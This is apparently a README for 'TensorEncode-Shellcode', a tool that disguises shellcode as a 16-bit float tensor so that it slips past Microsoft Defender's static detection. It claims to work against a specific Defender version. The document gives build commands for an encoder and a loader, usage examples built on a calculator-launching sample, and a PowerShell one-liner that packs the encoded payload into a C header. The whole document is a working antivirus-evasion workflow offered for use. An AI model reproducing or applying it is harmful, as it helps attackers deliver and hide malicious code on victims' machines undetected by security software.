# TensorEncode-Shellcode
Encode shellcode as a 16-bit float tensor to obfuscate it and aid in avoiding static detection. Working as of 12/8/2026 for Microsoft Defender version 4.18.26100.4. (Not a Windows Defender evasion technique for Runtime Protection.)

# Compile Encoder
```
cl /EHsc /std:c++20 /permissive- .\tensor_encoder.cpp WindowsApp.lib
```

# Encoder Usage
```
tensor_encoder.exe <input.bin> <output.bin>
```

Convert your .bin shellcode into a 16-bit float tensor (this example uses shellcode that opens calculator app)

```
.\tensor_encoder.exe .\cal.bin tensor_cal.bin
```

# Create the header 
Create the file the loader will need to include the tensor. Powershell oneliner:
```
$b=[IO.File]::ReadAllBytes(".\tensor_cal.bin"); "const unsigned char tensor_data[] = { " + (($b | ForEach-Object { "0x{0:X2}" -f $_ }) -join ", ") + " };`nconst unsigned int tensor_data_len = $($b.Length);" | Set-Content tensor.h
```

# Compile the loader
```
cl /EHsc /std:c++20 /permissive- .\tensor_load.cpp WindowsApp.lib
```
